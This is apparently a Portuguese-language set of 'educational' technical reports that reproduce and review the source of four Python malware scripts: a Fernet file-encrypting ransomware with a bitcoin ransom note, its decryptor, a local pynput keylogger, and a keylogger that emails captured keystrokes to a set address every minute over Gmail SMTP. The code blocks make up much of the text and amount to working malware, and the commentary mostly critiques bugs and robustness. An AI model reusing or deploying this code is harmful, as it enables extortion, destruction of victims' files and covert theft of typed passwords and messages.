## Relatório Técnico — Análise de Ransomware Educacional em Python
  Aviso Educacional e Ético: Este documento tem finalidade estritamente educacional e defensiva (análise de ameaças, threat modeling e resposta a incidentes). Não utilize ou adapte scripts de criptografia destrutiva em sistemas sem autorização explícita.

## Visão Geral
  O código analisado representa um protótipo didático de ransomware simétrico escrito em Python utilizando a biblioteca cryptography (módulo Fernet). Em cenários reais, ransomwares combinam criptografia assimétrica e simétrica para impedir que a vítima recupere a chave localmente, além de empregarem técnicas de persistência, movimentação lateral e exfiltração de dados. 
  No exemplo fornecido, o escopo é restrito a um diretório local (test_files) e a geração da chave ocorre no próprio host.

## Arquitetura e Fluxo de Execução
- Geração de chave (gerar_chave): cria uma chave simétrica Fernet e a salva em disco (chave.key).

- Descoberta de alvos (encontrar_arquivos): percorre recursivamente o diretório alvo ignorando o próprio script (com erro de digitação no nome) e arquivos .key.

- Criptografia (criptografar_arquivo): lê cada arquivo em modo binário, aplica Fernet.encrypt() e sobrescreve o conteúdo original.

- Nota de resgate (criar_mensagem_resgate): grava leia isso.txt com instruções fictícias de pagamento.

- Orquestração (main): integra as etapas anteriores e imprime confirmação no console.

## Análise Detalhada do Código
1. Imports e Dependências
```
from cryptography.fernet import Fernet
import os
```
- Fernet: implementação de criptografia autenticada simétrica (baseada em AES-128 no modo CBC com HMAC-SHA256 para integridade).
- os: abstração do sistema operacional usada aqui para caminhar por diretórios (os.walk) e manipular caminhos (os.path.join).

## Geração e Carregamento da Chave
```
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
    return chave

def carregar_chave():
    return open("chave.key", "rb").read()

```
- gerar_chave() cria uma chave codificada em URL-safe base64 e a persiste em chave.key.
- carregar_chave() está definida, mas não é chamada em main(). Em um fluxo de recuperação legítimo (em laboratório), seria a base para instanciar Fernet(chave) e usar decrypt().
- Ponto de atenção em carregar_chave(): o descritor de arquivo não usa with, o que é menos seguro em termos de gerenciamento de recursos do que um gerenciador de contexto.

## Criptografia de Arquivos
```
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```
- Abre o arquivo em leitura binária ("rb"), cifra o payload inteiro em memória e sobrescreve o arquivo original ("wb").
- Implicação de memória: arquivos muito grandes podem causar alto consumo de RAM ou falhas ao tentar ler tudo de uma vez.

## Enumeração de Alvos
````
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "rasonware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
````
- Usa os.walk para varrer subpastas.
- Filtra apenas nome != "rasonware.py" (note o typo rasonware em vez de ransomware) e sufixos .key. Não há exclusão de diretórios críticos do sistema, binários ou arquivos já cifrados.



## Nota de Resgate
````
def criar_mensagem_resgate():
    with open("leia isso.txt", "w") as f:
        f.write("seus arquivos foram criptografados!\n")
        f.write("envie 1 bitcoin para o endereço x e envie o comprovante!\n")
        f.write("depois disso, enviaremos a chave para voce recuperar seus dados")
````
- Cria um artefato textual no diretório de trabalho atual com a comunicação clássica de extorsão.

## Função Principal
````
def main():
    chave = gerar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")
````
- Limita a varredura à pasta test_files, o que ajuda em testes controlados, mas não protege contra erros de execução no meio do laço (ex.: permissão negada ou arquivo bloqueado).



## Relatório Técnico — Análise de Script de Recuperação (Decryption) em Python
  Aviso Educacional e Ético: Este documento tem finalidade estritamente educacional e defensiva (análise de reversão em laboratório, resposta a incidentes e validação de controles). Execute scripts de descriptografia apenas em ambientes isolados e sobre dados de teste autorizados.

## Visão Geral
  Este código implementa a contraparte de recuperação (descriptografia simétrica) do protótipo analisado anteriormente, também baseado na biblioteca cryptography (Fernet). Em um laboratório controlado, ele lê uma chave simétrica local (chave.key), percorre test_files e tenta restaurar o conteúdo original dos arquivos cifrados.

  Na prática de segurança ofensiva/defensiva real, atacantes raramente disponibilizam um recuperador funcional ao público, e a recuperação de incidentes de ransomware prioriza backups imutáveis ou chaves/ferramentas de descriptografia validadas (quando há falha criptográfica conhecida), em vez de scripts genéricos.

## Análise Detalhada do Código
1. Imports
````
from cryptography.fernet import Fernet
import os
````
- Fernet: fornece decrypt(), que valida o timestamp (se aplicável), verifica a assinatura HMAC-SHA256 e só então decifra o payload AES-128-CBC.
- os: usado para enumeração recursiva de arquivos (os.walk) e montagem de caminhos (os.path.join).

## Carregamento da Chave
````
def carregar_chave():
    return open("chave.key", "rb").read()
````
- Lê a chave simétrica em bytes a partir do diretório de trabalho atual.
- Assim como no primeiro script, não utiliza with, deixando o fechamento do arquivo delegado ao coletor de lixo do interpretador.

## Descriptografia de Arquivos
````
def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)
````
- Lê os bytes cifrados e chama f.decrypt(dados).
- Comportamento de integridade: se o arquivo não tiver sido cifrado com aquela chave (ou estiver corrompido/truncado), f.decrypt() lança cryptography.fernet.InvalidToken antes do segundo with sobrescrever o arquivo — o que evita destruir o arquivo cifrado naquela iteração, mas interrompe o programa inteiro.

## Enumeração de Alvos
````
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransonware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
````
- Coleta caminhos dentro de diretorio filtrando o nome literal "ransonware.py" e arquivos terminados em .key.
- Atenção: não filtra arquivos auxiliares como leia isso.txt (nota de resgate) nem verifica se o arquivo realmente contém um token Fernet válido.

## Função Principal
````
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")
````
- Imprime "Arquivos restaurados com sucesso" ao término do laço, mesmo que test_files esteja vazio (sem validação de quantidade processada).



## Relatório Técnico — Análise de Keylogger Local em Python (pynput)
  Aviso Educacional e Ético: Este relatório tem finalidade estritamente educacional e defensiva (análise de ameaças, threat modeling, detecção de endpoints e resposta a incidentes). Execute códigos de captura de eventos apenas em máquinas virtuais isoladas, com consentimento explícito e para fins de estudo.

## Análise Detalhada do Código
## Conjunto de Exclusão (IGNORAR)
````
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}
````
- Utiliza um set para consulta em tempo médio constante (O(1)).
- Cobre variações comuns como shift, shift_r, ctrl_l, alt_l, alt_r, caps_lock e cmd, mas deixa de fora variantes simétricas como ctrl_r ou teclas de função/navegação.

## Captura de Caracteres Imprimíveis e Teclas Especiais
````
def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.enteresc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")
````
- Ponto positivo em relação aos scripts anteriores: usa gerenciador de contexto with open(..., "a", encoding="utf-8"), evitando vazamento de descritores e tratando acentuação/UTF-8.
- Fluxo de exceção: teclas especiais do pynput não possuem .char, disparando AttributeError e caindo no mapeamento condicional.
- Mapeamento de backspace: grava um espaço (" ") em vez de tratar correção ou marcador explícito, o que altera a legibilidade do texto reconstruído.

## Inicialização do Listener
````
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
````


##Relatório Técnico — Análise de Keylogger com Exfiltração via SMTP (pynput + smtplib)

## Variáveis Globais e Credenciais
````
log = " "

EMAIL_ORIGEM = "emailorigem@gmail.com"
EMAIL_DESTINO = "emaildestino@gmail.com"
SENHA_EMAIL = "suasenhaaqui"
````

## Rotina de Exfiltração (enviar_email)
````
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = " "

    # agendar o envio
    Timer(60, enviar_email).start()
    
````
- O bloco try/except captura falhas de rede/autenticação (como Connection unexpectedly closed), mas não impede a execução de log = " " logo em seguida — descartando o buffer mesmo quando o envio falha.
- Timer(60, enviar_email).start() cria uma nova thread a cada 60 segundos sem referência para cancelamento (cancel()).

## Callback de Teclado (on_press)
````
def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+= " "
        elif key == keyboard.Key.enter:
            log+= "\n"
        elif key == keyboard.Key.backspace:
            log+= "[<]"
        else:
            pass #ignorar control shift, etc
````
- Mantém o buffer exclusivamente em memória (reduzindo I/O de disco em relação ao logger que abre log.txt a cada tecla, mas aumentando o risco de perda de dados se o processo cair).
- Acessa log de forma concorrente com enviar_email() sem threading.Lock.


